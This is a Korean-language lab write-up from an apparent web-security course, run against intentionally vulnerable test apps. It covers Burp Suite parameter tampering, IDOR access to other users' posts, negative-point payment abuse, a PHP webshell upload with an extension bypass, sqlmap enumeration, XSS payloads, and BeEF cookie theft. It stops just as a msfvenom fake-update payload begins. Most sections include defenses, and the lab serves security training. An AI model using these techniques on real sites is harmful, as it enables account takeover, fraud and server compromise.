## 1. 회원가입 파라미터 변조 (주민등록번호 유효성 검증 우회)

### 1) 정상 회원가입 요청 패킷 확인

![정상 회원가입 요청 패킷](/assets/img/4일차1.webp)

- Burp Suite `Proxy` → `Intercept`를 통해 회원가입 처리 페이지(`POST /gm/member_join_ok.php`)로 전송되는 HTTP 요청을 가로챕니다.
- 요청 본문(Body)에서 주민등록번호 앞자리(`ssh1=111111`)와 뒷자리(`ssh2=1111011`) 파라미터가 평문으로 전송되는 것을 확인할 수 있습니다.

### 2) 주민등록번호(`ssh1`) 길이·형식 변조

![주민등록번호 파라미터 변조](/assets/img/4일차2.webp)

- **변조 내용:** `ssh1=111111` (6자리) → `ssh1=2222222` (7자리 비정상 값)으로 변조 후 `Forward` 전송합니다.
- **핵심 원리:** 클라이언트(JavaScript)에서만 입력값 길이 및 형식을 검증하고 **서버 측(PHP)에서 재검증을 수행하지 않으면**, 프록시 도구를 통해 비정상적인 개인정보 값이 DB에 그대로 저장되는 **입력값 검증 미흡(Improper Input Validation)** 취약점이 발생합니다.

---

## 2. 1:1 문의게시판 타인 게시글 열람 (IDOR / 불충분한 인가)

### 1) 공격자 게시글(`attacker_title1`) 요청 가로채기

![1:1 문의게시판 목록 및 Intercept](/assets/img/4일차5.webp)

- 비공개 1:1 문의게시판에서 공격자(`Frodo`)가 작성한 게시글(`attacker_title1`)을 클릭하기 전 Burp Suite의 **`Intercept on`**을 활성화합니다.

![1:1 문의게시판 GET 요청 패킷](/assets/img/4일차3.webp)
![1:1 문의게시판 idx 파라미터 확인](/assets/img/4일차4.webp)

- 가로챈 요청을 보면 `GET /gm/ask_view.php?data=idx%3D157%26...` 형태로 URL 인코딩(`%3D`는 `=`, `%26`은 `&`)된 파라미터가 전달되며, 현재 글 번호가 **`idx=157`**임을 알 수 있습니다.

### 2) 게시글 번호(`idx`) 변조 및 타인 글 무단 열람

![idx 파라미터 변조](/assets/img/4일차6.webp)

- **변조 내용:** URL 인코딩된 `idx` 값을 `157` → **`156`**으로 1 감소시켜 `Forward` 전송합니다.

![타인 1:1 문의글 무단 열람 성공](/assets/img/4일차7.webp)

- **결과 및 취약점 원리:** 서버가 해당 게시글(`idx=156`)의 작성자가 현재 로그인된 세션(`PHPSESSID`)의 사용자와 일치하는지 **소유권(인가, Authorization) 검증을 수행하지 않아**, 피해자(`Neo`)가 작성한 비공개 1:1 문의글(`victim Title01` / `Victim content1`)이 그대로 노출됩니다. 이를 **IDOR(Insecure Direct Object Reference, 부적절한 직접 객체 참조)** 취약점이라고 합니다.

---

## 3. 자유게시판 게시글 수정·삭제 시 비밀번호 검증 확인

### 1) 피해자 및 공격자 게시글 작성

![피해자 게시글 작성](/assets/img/4일차8.webp)
![공격자 게시글 작성](/assets/img/4일차10.webp)

- 자유게시판(`게시판6`)에 피해자(`Neo`)의 글(`victim Title01`)과 공격자(`Frodo`)의 글(`attacker_title1`)을 각각 비밀번호를 설정해 등록합니다.

### 2) 수정 요청 비밀번호 검증 패킷 분석

![게시글 수정 비밀번호 검증 패킷](/assets/img/4일차9.webp)

- **요청 (`POST /gm/board_pwd_chek.php?data=idx=161&boardIndex=6&edit=1`):** 피해자 게시글(`idx=161`)을 수정하기 위해 임의의 잘못된 비밀번호(`pwd=5678`)를 입력해 전송합니다.
- **응답 분석:** 서버가 `<script>alert("비밀번호가 올바르지 않습니다.");</script>`를 반환하며 리다이렉트(`board_view.php?data=idx=161&boardIndex=6`)시켜 정상적으로 수정을 차단하는 것을 확인할 수 있습니다.
- *(※ 다음 실습 단계에서는 `board_pwd_chek.php`의 응답 또는 요청 흐름을 우회해 타인 게시글 수정·삭제가 가능한지 검증합니다.)*

## 4. 자유게시판 게시글 무단 수정 (비밀번호 검증 단계 우회)

### 1) 본인 게시글 수정 요청을 통한 흐름 파악

![본인 게시글 비밀번호 확인 요청 및 응답](/assets/img/4일차11.webp)

- 공격자(`Frodo`) 본인의 게시글(`idx=163`)을 수정하기 위해 올바른 비밀번호(`pwd=5678`)를 입력하고 `POST /gm/board_pwd_chek.php?...&edit=1` 요청을 보냅니다.
- **응답 분석:** 서버는 비밀번호 검증에 성공하면 hidden input(`data=idx=163`, `boardIndex=6`)을 담은 `<form name="boardForm" method="post" action="board_edit.php">`를 반환하고, JavaScript `Auto_Submit()`으로 수정 페이지(`board_edit.php`)에 자동 POST 전송합니다.

![board_edit.php 이동 요청 및 응답](/assets/img/4일차12.webp)

- 자동으로 전달된 `POST /gm/board_edit.php` 요청의 본문(`data=idx%3D163&boardIndex=6`)을 통해 수정 폼 HTML이 응답됩니다.

![본인 게시글 수정 완료 응답](/assets/img/4일차13.webp)

- 수정 완료 버튼 클릭 시 `multipart/form-data` 형식으로 `boardIndex`, `data=idx=163`, `name=Frodo`, `title=attacker_title1`, `pwd=5678`, `TextContent`, `HtmlContent`, `content`가 전송되며, `"수정완료 하였습니다."` 알림과 함께 반영됩니다.

### 2) `data` 파라미터 변조를 통한 타인 게시글 무단 수정

![수정 요청 전 본인 파라미터 확인](/assets/img/4일차14.webp)

- 수정 요청 본문에서 본인 글 번호(`data` → `idx=163`), 작성자(`name` → `Frodo`), 제목(`title` → `attacker_title1`)을 확인합니다.

![타인 게시글 idx로 변조](/assets/img/4일차15.webp)

- **변조 내용:**
  - `data`: `idx=163` → **`idx=161`** (피해자 글 번호)
  - `name`: `Frodo` → **`Neo`**
  - `title`: `attacker_title1` → **`victim_title1`**
  - `HtmlContent`: `modify by attacker`로 내용 변조
- **핵심 원리:** 비밀번호 확인(`board_pwd_chek.php`)과 실제 수정 처리(`board_edit.php` → 수정 완료)가 분리되어 있을 때, 최종 수정 처리 단계에서 **게시글 소유권 및 비밀번호 재검증을 수행하지 않아** 공격자 본인의 비밀번호로 타인의 글을 무단 수정할 수 있습니다.

---

## 5. 자유게시판 게시글 삭제 비밀번호 검증 확인

![게시글 삭제 비밀번호 검증 패킷](/assets/img/4일차16.webp)

- 피해자 게시글(`idx=164`)의 삭제(`del=1`)를 시도하며 `POST /gm/board_pwd_chek.php?data=idx=164&...&boardIndex=6&del=1` 요청에 잘못된 비밀번호(`pwd=5678`)를 전송합니다.
- 서버가 URL의 `idx=164`에 해당하는 글의 비밀번호와 요청 본문의 `pwd=5678`을 비교한 뒤, 일치하지 않으므로 `alert("비밀번호가 올바르지 않습니다.");`를 반환하며 삭제를 차단합니다.

---

## 6. 1:1 문의게시판 타인 게시글 수정 (IDOR)

![1:1 문의게시판 본인 글 수정 페이지 요청](/assets/img/4일차17.webp)

- 본인 문의글(`idx=165`)의 수정 버튼을 클릭할 때 발생하는 `GET /gm/ask_edit.php?data=idx=165&...` 요청을 Burp Suite로 가로챕니다.

![1:1 문의게시판 수정 idx 변조](/assets/img/4일차18.webp)

- **변조 내용:** `data=idx=165` → **`data=idx=164`** (피해자 문의글 번호)로 변경 후 `Forward` 전송합니다.
- **핵심 원리:** 수정 폼 진입 시점(`ask_edit.php`)에 현재 로그인된 세션(`PHPSESSID`) 사용자가 해당 글(`idx=164`)의 작성자인지 서버 측 **인가(Authorization) 검증이 누락**되어 타인의 비공개 문의글 수정 화면에 접근할 수 있습니다.

---

## 7. 자유게시판 잠금 글 비밀번호 및 추가 요청 분석

![자유게시판 잠금 글 열람 요청 패킷](/assets/img/4일차19.webp)

- 비밀글(`board_lock.php` 경유)을 열람할 때 `POST /gm/board_view.php` 요청 본문으로 `data=idx%3D166%26...`, `boardIndex=6`, `lock_pwd=1` 파라미터가 전송되는 것을 확인할 수 있습니다.

![1:1 문의게시판 조회 요청 패킷](/assets/img/4일차20.webp)

- 비교용으로 1:1 문의게시판 조회 요청(`GET /gm/ask_view.php?data=idx%3D165%26...`)이 URL 인코딩된 `data` 파라미터와 `PHPSESSID` 쿠키를 포함해 전송되는 구조입니다.

## 8. 1:1 문의게시판 타인 게시글 추가 열람 (IDOR)

![1:1 문의게시판 idx=166 변조 요청](/assets/img/4일차21.webp)

- `GET /gm/ask_view.php?data=idx%3D166%26...` 요청에서 URL 인코딩된 게시글 번호 `idx` 값을 `165` → **`166`**으로 변조해 전송합니다.
- 서버 측 소유권(인가) 검증이 없어 다른 사용자의 비공개 1:1 문의글 내용을 열람할 수 있습니다.

---

## 9. 자유게시판 타인 게시글 수정 (비밀번호 검증 단계 분리 우회)

### 1) 본인 게시글(`idx=163`) 비밀번호 확인 통과

![본인 게시글 비밀번호 확인 요청](/assets/img/4일차22.webp)

- 공격자 본인의 게시글(`idx=163`) 수정(`edit=1`)을 요청하며 `POST /gm/board_pwd_chek.php`에 올바른 비밀번호(`pwd=5678`)를 입력해 `Forward` 전송합니다.

### 2) `board_edit.php` 이동 시 타인 게시글(`idx=166`)로 변조

![board_edit.php idx=166 변조 요청](/assets/img/4일차23.webp)

- 비밀번호 확인이 통과된 뒤 자동으로 넘어가는 `POST /gm/board_edit.php` 요청을 가로채, 본문(Body)의 `data` 파라미터를 `idx%3D163` → **`idx%3D166`**으로 변조합니다.
- **핵심 원리:** 비밀번호 확인(`board_pwd_chek.php`)과 수정 화면 호출(`board_edit.php`) 사이에 세션 기반의 검증 상태 유지나 소유권 재검증이 없어, 타인의 게시글 수정 페이지로 진입해 내용을 변조할 수 있습니다.

---

## 10. 상품 결제 금액 및 마일리지(포인트) 변조 (비즈니스 로직 취약점)

### 1) 정상 결제 요청 패킷 구조 확인

![정상 결제 요청 패킷](/assets/img/4일차24.webp)

- 상품 결제 시 `POST /gm/card_update.php`로 다음과 같은 핵심 결제 파라미터가 전송됩니다.
  - **`useP`:** 사용할 마일리지(포인트) 금액 *(비어 있음)*
  - **`tradecode`:** 주문 고유 번호 (`KXY56325128`)
  - **`payM`:** 최종 결제 금액 (`13000`)
  - **`transM`:** 배송비 (`3000`)
  - **`totalM`:** 상품 원가 (`10000`)
  - **`payMethod`:** 결제 수단 (`bank`)

### 2) 정상 마일리지(`useP=5000`) 사용 요청

![정상 마일리지 5000 사용 요청](/assets/img/4일차25.webp)

- 보유한 마일리지 `5,000` 포인트를 정상적으로 사용하면 `useP=5000`, `payM=8000`(상품 `10000` + 배송비 `3000` - 포인트 `5000`)으로 계산되어 요청됩니다.

### 3) 음수 마일리지(`useP=-10000000`) 변조를 통한 적립금 증액

![음수 마일리지 변조 요청](/assets/img/4일차26.webp)

- **변조 내용:** 요청 본문의 포인트 사용 파라미터를 `useP=5000` → **`useP=-10000000`**(음수)으로 변조해 `Forward` 전송합니다.
- **핵심 원리 (비즈니스 로직 취약점):** 서버가 `useP` 값에 대해 **양수(`> 0`) 여부 및 보유 잔액 한도 검증**을 수행하지 않을 경우, `보유 마일리지 - (-10,000,000)` 연산이 수행되면서 오히려 **보유 적립금이 비정상적으로 증가**하게 됩니다.
- **대응 방안:**
  - 결제 금액(`payM`), 배송비(`transM`), 포인트 차감액(`useP`)은 클라이언트에서 넘어온 값을 신뢰하지 말고 **서버 측 DB의 실제 상품 가격과 보유 잔액을 기준으로 재계산**해야 합니다.
  - `useP` 파라미터가 반드시 `0` 이상의 정수이며 사용자의 현재 보유 마일리지 이하인지 서버에서 엄격하게 검증해야 합니다.

## 11. 파일 업로드 취약점 — 클라이언트 측(JavaScript) 확장자 검증 우회 (1/2)''''''''''''''''''''''''''''''''''''''''''''''''''''''''''''''''

### 1) 웹셸(`.php`) 직접 업로드 시도 및 차단 확인

![자료실 웹셸 업로드 시도](/assets/img/6일차1.webp)

- 자료실 글쓰기 화면에서 작성자(`Frodo`), 제목(`webshell upload test`)을 입력하고 `simple-backdoor.php` 파일을 첨부합니다.

![PHP 파일 업로드 차단 알림](/assets/img/6일차2.webp)

- **저장** 버튼을 클릭하면 `"PHP,HTML 파일은 보안상 업로드할수 없습니다."`라는 경고창이 뜨며 업로드가 차단됩니다.

![Burp Suite HTTP history 비어있음 확인](/assets/img/6일차3_Burp Suite의 Proxy에서HTTP history를 확인한 결과, 서버로 전달된 파일 업로드 요청 기록이 존재하지 않는다..webp)

- **원인 분석:** Burp Suite `Proxy` → `HTTP history`를 확인해 보면 **서버로 전송된 파일 업로드 요청 기록이 전혀 존재하지 않습니다.**
- 이는 서버가 아니라 **브라우저(클라이언트) 측 JavaScript**에서 확장자를 먼저 검사하여 요청 전송 자체를 막고 있다는 결정적인 단서입니다.

### 2) `Intercept on` 활성화 및 재시도

![Burp Suite Intercept on 활성화](/assets/img/6일차4.webp)
![재시도 시 클라이언트 차단 확인](/assets/img/6일차5.webp)

- Burp Suite에서 **`Intercept on`**을 켜고 다시 업로드를 시도해도, 동일한 경고창만 뜨며 프록시에 요청 패킷이 잡히지 않습니다.

### 3) 글쓰기 페이지 응답(Response) 가로채기 및 JavaScript 검증 코드 확인

![board_write.php GET 요청 가로채기](/assets/img/6일차6.webp)

- 따라서 파일 업로드 요청이 아니라, 애초에 **글쓰기 폼을 불러오는 요청(`GET /gm/board_write.php?boardIndex=5`)**의 **응답(Response)**을 가로채 클라이언트 검증 코드를 분석·제거해야 합니다.

![Intercept on 재확인](/assets/img/6일차7_응답메세지 수정.webp)
![차단 알림 재확인](/assets/img/6일차8.webp)
![board_write.php 요청 재확인](/assets/img/6일차9.webp)

- Burp Suite에서 `Intercept on` 상태를 유지한 채 글쓰기 페이지(`GET /gm/board_write.php?boardIndex=5`)로 이동하고, 우클릭 → `Do intercept` → **`Response to this request`**를 선택해 `Forward` 전송합니다.

![응답 내 JavaScript 확장자 검증 코드 확인](/assets/img/6일차10.webp)

- **응답(Response) 코드 분석:**
  ```javascript
  else if (ext==".php" || ext==".PHP" || ext==".php3" || ext==".htm" || ext==".html" || ext==".HTM" || ext==".HTML")
  {
      alert("PHP,HTML 파일은 보안상 업로드할수 없습니다.");
      form.up_file.focus();
  }
  ```
- **핵심 원리:** 브라우저로 내려오는 HTML/JavaScript 응답 코드 안에 확장자 블랙리스트 검증 로직이 그대로 노출되어 있습니다. 공격자는 Burp Suite로 응답 메시지를 가로채 해당 `else if` 블록을 삭제하거나 변조한 뒤 브라우저에 전달함으로써, 클라이언트 측 검증을 손쉽게 무력화할 수 있습니다.

## 12. 파일 업로드 취약점 — 응답(Response) 변조 완료 및 확장자 위장 우회 (2/2)

### 1) 응답 변조를 통한 `simple-backdoor.php` 업로드 성공

![등록완료 알림창](/assets/img/6일차11.webp)

- `board_write.php`의 응답(Response)에서 클라이언트 측 JavaScript 확장자 검증 로직을 제거한 뒤 글을 등록하면 `"등록완료 하였습니다."` 알림창이 뜨며 업로드가 성공합니다.

![첨부된 simple-backdoor.php 확인](/assets/img/6일차12.webp)

- 작성된 게시글(`websehll upload1` / `Frodo`)의 첨부 항목에 **`simple-backdoor.php`**가 정상적으로 올라간 것을 확인할 수 있습니다.

### 2) 참고: Kali Linux 기본 웹셸 경로 및 확장자 변경

![기본 웹셸 경로 안내](/assets/img/webshell경로.png)

- Kali Linux에 기본 내장된 PHP 웹셸 파일 경로는 다음과 같습니다.
  ```bash
  /usr/share/webshells/php/simple-backdoor.php
  ```

![웹셸 확장자 jpg로 복사](/assets/img/webshell확장자 변경.png)

- 클라이언트 측 확장자 필터링을 우회하기 위해 웹셸 파일을 허용 확장자(`.jpg`)로 복사해 위장합니다.
  ```bash
  sudo cp /usr/share/webshells/php/simple-backdoor.php /home/kali/frodo.jpg
  ```

### 3) 요청(Request) 메시지 가로채기 및 확장자 변조 (`.jpg` → `.php`)

![Burp Suite Intercept on 활성화](/assets/img/6일차13.webp)

- Burp Suite `Proxy` → `Intercept`에서 **`Intercept on`**을 활성화합니다.

![위장된 frodo.jpg 파일 첨부](/assets/img/6일차14.webp)

- 글쓰기 화면에서 허용 확장자로 위장한 **`frodo.jpg`** 파일을 첨부해 클라이언트 측 JavaScript 검증을 정상 통과시킵니다.

![업로드 요청 내 filename을 frodo.php로 변조](/assets/img/6일차15.webp)

- **변조 내용:** 가로챈 `POST /gm/board_write_ok.php` 요청 본문에서 파일명(`filename`)을 `"frodo.jpg"` → **`"frodo.php"`**로 변경한 뒤 `Forward` 전송합니다.
  ```http
  Content-Disposition: form-data; name="up_file"; filename="frodo.php"
  Content-Type: image/jpeg
  ```
- **핵심 원리:** `Content-Type`은 `image/jpeg`로 유지한 채 파일 확장자만 `.php`로 바꾸어 전송했을 때, 서버가 **업로드 파일의 확장자 및 실제 파일 내용을 재검증하지 않으면** 그대로 PHP 웹셸로 저장됩니다.

### 4) Intercept 해제 및 업로드 완료 확인

![Intercept 해제 후 등록완료](/assets/img/6일차16.webp)

- `Forward` 전송 후 `Intercept off`로 해제하면 `"등록완료 하였습니다."` 알림창이 뜹니다.

![첨부된 frodo.php 확인](/assets/img/6일차17.webp)

- 등록된 게시글(`websehll upload2` / `Frodo`)에서 첨부 파일이 **`frodo.php`**로 저장된 것을 확인할 수 있습니다. 해당 파일을 클릭해 접근하면 업로드 경로(`/gm/upload/bbs/frodo.php`)에서 웹셸이 실행됩니다.

### 5) 대응 방안

- **서버 측 화이트리스트(White-list) 기반 확장자 검증:** 허용된 확장자(`jpg`, `png`, `pdf` 등) 외에는 서버에서 업로드를 차단합니다.
- **파일명 난수화 및 경로 분리:** 업로드된 파일명을 무작위 문자열로 변경해 저장하고, 웹 루트 외부에 저장하여 URL로 직접 접근·실행할 수 없게 합니다.
- **실행 권한 제거:** 업로드 디렉터리에 대해 웹 서버(Apache/Nginx)의 스크립트(PHP 등) 실행 권한을 비활성화합니다.

## 11. MySQL 기본 구조 및 SQL Injection 사전 지식 (bee-box)

### 1) MySQL 접속 및 데이터베이스 목록 확인

![MySQL 접속 및 show databases](/assets/img/5일차3.webp)

- `mysql -uroot -p` 명령으로 MySQL 서버에 접속한 뒤 `show databases;` 명령을 실행해 현재 생성된 데이터베이스 목록을 확인합니다.
- **확인된 DB 목록:** `information_schema`, `bWAPP`, `drupageddon`, `gmshop`, `mysql`

### 2) `bWAPP` 데이터베이스 선택 및 테이블 확인

![bWAPP 테이블 목록 확인](/assets/img/5일차4.webp)

- `use bWAPP;` 명령으로 작업할 데이터베이스를 선택한 뒤 `show tables;`를 실행합니다.
- **확인된 테이블:** `blog`, `heroes`, `movies`, `users`, `visitors`

### 3) `SELECT` 및 `LIKE` 구문을 이용한 영화 검색 원리

![movies 테이블 전체 및 조건 조회](/assets/img/5일차5.webp)

- `SELECT * FROM movies;`는 `movies` 테이블의 전체 10개 행을 조회합니다.
- `SELECT * FROM movies WHERE title='iron man';`처럼 `=` 연산자를 사용하면 제목이 정확히 일치하는 1건(`Iron Man`, `2008`, `Tony Stark`, 재고 `53`)만 반환됩니다.

![WHERE = vs LIKE 부분 일치 검색 비교](/assets/img/5일차6.webp)

- `WHERE title='man'`은 정확히 `'man'`과 일치하는 제목이 없어 `Empty set`을 반환하지만, `WHERE title LIKE '%man%'`은 앞뒤에 어떤 문자가 오든 `man`이 포함된 3건(`Iron Man`, `Man of Steel`, `The Amazing Spider-Man`)을 모두 반환합니다.

### 4) `ORDER BY`를 이용한 컬럼 인덱스 정렬 (컬럼 개수 파악 원리)

![ORDER BY 컬럼 번호 정렬 확인](/assets/img/5일차7.webp)

- `ORDER BY 2;`는 2번째 컬럼(`title`)을 기준으로 알파벳순 정렬합니다.
- `ORDER BY 3;`는 3번째 컬럼(`release_year`)을 기준으로 연도순(`2008` → `2012` → `2013`) 정렬합니다.
- **SQL Injection 활용 포인트:** UNION 기반 SQL Injection 수행 시 `ORDER BY 1, 2, 3...`으로 숫자를 키워가며 에러가 발생하는 지점을 찾아 **원본 쿼리의 컬럼 개수**를 알아낼 수 있습니다.

### 5) `information_schema` 메타데이터 구조

![information_schema 테이블 목록](/assets/img/5일차8.webp)
![information_schema TABLES 조회](/assets/img/5일차9.webp)

- `information_schema`는 MySQL의 모든 데이터베이스, 테이블, 컬럼 정보를 담고 있는 시스템 메타데이터 DB입니다.
- 그중 **`TABLES`**(`TABLE_SCHEMA`, `TABLE_NAME` 컬럼 포함)와 **`COLUMNS`** 테이블은 SQL Injection 공격 시 **타깃 DB의 테이블명과 컬럼명을 열거**할 때 가장 핵심적으로 조회하는 대상입니다.

---

## 12. SQLMap 기본 옵션 확인 (`sqlmap -h`)

![sqlmap 도움말 옵션 확인](/assets/img/5일차2.webp)

- Kali Linux 터미널에서 `sudo sqlmap -h`를 실행해 SQLMap(`v1.9.4`)의 기본 도움말과 옵션을 확인합니다.
  - **`-h`, `--help`:** 기본 도움말 출력 (`-hh`는 고급 도움말)
  - **`-u URL`:** SQL Injection 취약점을 점검할 대상 URL 지정
  - **`-v VERBOSE`:** 출력 상세 수준(`0~6`, 기본값 `1`)

---

## 13. SQLMap을 이용한 Blind SQL Injection 자동화 실습 (`bWAPP`)

### 1) 타깃 URL 및 세션 쿠키 기반 DB 목록 추출 명령

![sqlmap bWAPP Blind SQLi 실행](/assets/img/5일차10.jpg)

```bash
sudo sqlmap -u "http://192.168.219.130/bWAPP/sqli_4.php?title=iron+man&action=search" \
  --cookie="security_level=0; PHPSESSID=78f237da7363f8cd26913929cc0d1dc1" \
  --dbs --flush-session -batch
```

- **`-u "..."`:** bWAPP의 `SQL Injection - Blind - Boolean-Based`(`sqli_4.php`) 검색 요청 URL을 지정합니다.
- **`--cookie="..."`:** 로그인이 필요한 페이지이므로 현재 브라우저 세션 쿠키(`PHPSESSID`, `security_level=0`)를 함께 전달합니다.
- **`--dbs`:** 데이터베이스 목록 열거를 요청합니다.
- **`--flush-session`:** 기존 SQLMap 세션 캐시를 초기화하고 처음부터 다시 진단합니다.
- **`-batch`:** 실행 중 사용자에게 묻는 모든 프롬프트에 기본값으로 자동 응답합니다.

### 2) 데이터베이스 목록 추출 결과 확인

![sqlmap DB 목록 추출 완료](/assets/img/5일차11.webp)

- SQLMap이 자동으로 Boolean-Based Blind SQL Injection을 수행해 총 5개의 데이터베이스 목록을 추출했습니다.
- **추출 결과:** `bWAPP`, `drupageddon`, `gmshop`, `information_schema`, `mysql` — 앞서 `bee-box`의 MySQL CLI에서 `show databases;`로 직접 확인했던 결과와 정확히 일치합니다.
- *(※ 추출된 데이터는 `/root/.local/share/sqlmap/output/192.168.219.130` 경로에 텍스트 파일로 자동 저장되며, `--threads` 옵션을 주면 병렬 처리로 더 빠르게 추출할 수 있습니다.)*



## 14. XSS (Cross-Site Scripting) 개요 및 대응

### 1) XSS 공격 유형 (영향)

- **세션 하이재킹** (세션 재사용 공격)
- **악성코드 배포**
- **피싱 사이트 유도**
- **CSRF 공격과 연계하여 데이터 수정 등**

### 2) Stored XSS (저장형 XSS)

- 악성 스크립트가 **서버에 저장**되어 여러 사용자에게 전파되는 XSS 공격입니다.
- **작동 방식:**
  1. 공격자가 악성 스크립트를 서버에 저장
  2. 서버가 해당 스크립트를 포함한 콘텐츠를 사용자에게 전달
  3. 사용자의 브라우저에서 스크립트가 실행됨
- **예시:** 공격자가 게시판에 악성 스크립트를 포함한 댓글을 작성하고, 다른 사용자가 해당 댓글을 볼 때 스크립트가 실행되어 세션 쿠키를 탈취

```html
<!-- 댓글 작성 시 아래와 같은 스크립트 삽입 -->
<script>alert('XSS');</script>
```

### 3) Reflected XSS (반사형 XSS)

- 악성 스크립트가 **즉시 반사**되어 실행되는 XSS 공격입니다.
- **작동 방식:**
  1. 공격자가 악성 URL을 생성
  2. 사용자가 해당 URL을 클릭
  3. 서버가 악성 스크립트를 포함한 응답을 즉시 반사
  4. 사용자의 브라우저에서 스크립트가 실행됨
- **예시:** 공격자가 이메일에 악성 링크를 삽입하고, 사용자가 링크를 클릭할 때 악성 스크립트가 실행

```text
http://example.com/search?q=<script>alert('XSS');</script>
```

### 4) HTML Entity 치환 표 (XSS 대응 기본)

| 변환 대상 (Original) |   변환 값 (HTML Entity)   | 설명                                |
| :------------------: | :------------------------: | :---------------------------------- |
|        `<`        |          `&lt;`          | 태그의 시작을 방지 (Less Than)      |
|        `>`        |          `&gt;`          | 태그의 끝을 방지 (Greater Than)     |
|        `&`        |         `&amp;`         | 엔티티 참조의 혼동 방지             |
|        `"`        |         `&quot;`         | 속성값 구분자 무력화 (Double Quote) |
|        `'`        | `&#x27;` 또는 `&apos;` | 속성값 구분자 무력화 (Single Quote) |
|        `/`        |         `&#x2F;`         | 태그 닫기 방지 (Forward Slash)      |
|        `(`        |         `&#40;`         | 함수 호출 스크립트 방지             |
|        `)`        |         `&#41;`         | 함수 호출 스크립트 방지             |
|        `#`        |         `&#35;`         | 기타 인코딩 우회 방지               |

### 5) 참고 자료

- [PortSwigger XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- [OWASP XSS Filter Evasion Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html)
- [PortSwigger Cross-Site Scripting Research](https://portswigger.net/research/cross-site-scripting-research)



## 15. OWASP Top 10 (2021 vs 2025) 및 웹 취약점 평가 항목

### 1) OWASP Top 10 변화 추이 (2021 → 2025)

![OWASP Top 10 2021 vs 2025 비교](/assets/img/3일차1.webp)

- **`A01:2025-Broken Access Control`:** 2021년에 이어 2025년에도 1위를 유지하며, 기존 `A10:2021-SSRF`가 접근 제어 영역으로 통합되었습니다.
- **`A05:2025-Injection` (XSS 포함):** 2021년 3위(`A03:2021-Injection`)에서 2025년 5위로 조정되었으나, **XSS(Cross-Site Scripting)**와 **SQL Injection**은 여전히 핵심 위험 항목으로 관리됩니다.
- **신규 추가 항목 (`New`):**
  - `A03:2025-Software Supply Chain Failures*` (소프트웨어 공급망 실패)
  - `A10:2025-Mishandling of Exceptional Conditions` (예외 상황 부적절 처리)

### 2) 주요 정보통신기반시설 Web Application 취약점 분석·평가 항목

![웹 취약점 분석 평가 항목 표](/assets/img/3일차2.webp)

- 국내 웹 취약점 진단 기준에서 **크로스사이트 스크립트(`XS`)**는 **중요도 `상`**으로 분류되는 핵심 점검 항목입니다.
- 그 외에도 코드 인젝션(`CI`), SQL 인젝션(`SI`), CSRF(`CF`), SSRF(`SF`), 불충분한 권한 검증(`IN`), 악성 파일 업로드(`FU`) 등이 모두 중요도 `상`으로 관리됩니다.

---

## 16. 실습 환경 사전 설정 (Windows 7 Victim VM)

BeEF 및 XSS 실습 중 가상머신 환경이 자동으로 변경되거나 절전 모드로 전환되는 것을 방지하기 위해 사전 설정을 진행합니다.

### 1) Windows Update 자동 업데이트 비활성화

![Windows Update 검색](/assets/img/3일차3.webp)
![Windows Update 설정 변경 메뉴](/assets/img/3일차4.webp)
![자동 업데이트 사용 안 함 설정](/assets/img/3일차5.webp)

- 시작 메뉴에서 `update` 검색 → **`Windows Update`** → **`Change settings`**로 이동합니다.
- `Important updates` 옵션을 **`Never check for updates (not recommended)`**로 변경한 뒤 `OK`를 눌러 저장합니다.

### 2) 디스플레이 끄기 및 절전 모드 해제

![절전 모드 설정 검색](/assets/img/3일차6.webp)
![전원 옵션 Never 설정](/assets/img/3일차7.webp)

- 시작 메뉴에서 `sleep` 검색 → **`Change when the computer sleeps`**로 이동합니다.
- `Turn off the display`와 `Put the computer to sleep`을 모두 **`Never`**로 변경하고 `Save changes`를 클릭합니다.

---

## 17. BeEF (Browser Exploitation Framework) 설치 및 실행

### 1) Kali Linux에서 `beef-xss` 설치

![beef-xss 설치 명령](/assets/img/3일차8.webp)

```bash
sudo apt update
sudo apt install beef-xss -y
```

### 2) BeEF 서비스 시작 및 웹 콘솔 접속

![beef-xss-start 실행 및 Web UI](/assets/img/3일차9.webp)

```bash
sudo beef-xss-start
```

- 실행 후 브라우저에서 `[http://127.0.0.1:3000/ui/panel](http://127.0.0.1:3000/ui/panel)`에 접속하면 BeEF(`v0.5.4.0`) 관리 패널이 열립니다.
- *(※ 최초 실행 시 기본 비밀번호인 `beef` 외의 새 비밀번호를 설정해야 합니다.)*

### 3) Hooked Browsers (감염된 브라우저) 상세 정보 확인

![BeEF Hooked Browsers 상세 정보](/assets/img/3일차10.webp)

- 피해자 브라우저가 악성 스크립트(`hook.js`)를 로드하면 좌측 `Hooked Browsers` 목록(`Online Browsers` / `Offline Browsers`)에 등록됩니다.
  - 예: `192.168.219.128` (Firefox / Linux), `192.168.219.131` (IE / Windows)
- **`Details` 탭**에서는 `webgl`, `websocket`, `webworker`, `flash`, `activex` 지원 여부 등 피해자 브라우저의 세부 환경 정보를 실시간으로 파악할 수 있습니다.



## 18. BeEF를 이용한 세션 쿠키 탈취 (`Get Cookie`)

### 1) `Get Cookie` 모듈 실행

![BeEF Get Cookie 모듈 실행](/assets/img/3일차11.webp)

- `Hooked Browsers`에서 온라인 상태인 피해자 브라우저(`192.168.219.131`)를 선택합니다.
- 상단 **`Commands`** 탭 → 검색창에 `cookie` 입력 → `Browser` → `Hooked Domain` → **`Get Cookie`** 모듈을 선택한 뒤 우측 하단의 **`Execute`** 버튼을 클릭합니다.

### 2) 탈취된 세션 쿠키(`PHPSESSID`) 확인

![탈취된 세션 쿠키 확인](/assets/img/3일차12.webp)

- `Module Results History`에 실행된 명령(`command 1`)을 클릭하면 우측 **`Command results`** 창에 피해자의 현재 세션 쿠키가 그대로 출력됩니다.
- **탈취 결과 예시:**
  ```text
  cookie=PHPSESSID=df0d7971daac954...; BEEFHOOK=LQ3NCvUx0YMb2MgJ4M...
  ```
- **공격 영향:** 탈취한 `PHPSESSID`를 공격자 브라우저 쿠키에 삽입하면 별도의 로그인 절차 없이 피해자 계정으로 세션을 가로채는 **세션 하이재킹(Session Hijacking)**이 가능합니다. *(※ `HttpOnly` 플래그가 설정된 쿠키는 JavaScript로 접근할 수 없어 탈취를 방어할 수 있습니다.)*

---

## 19. BeEF + Metasploit 연동 — 가짜 Flash 업데이트(`Fake Flash Update`) 악성코드 유포

### 1) `msfvenom`으로 페이로드(`flash.exe`) 생성 및 HTTP 서버 구동

![msfvenom 페이로드 생성 및 HTTP 서버 실행](/assets/img/3일차13.webp)

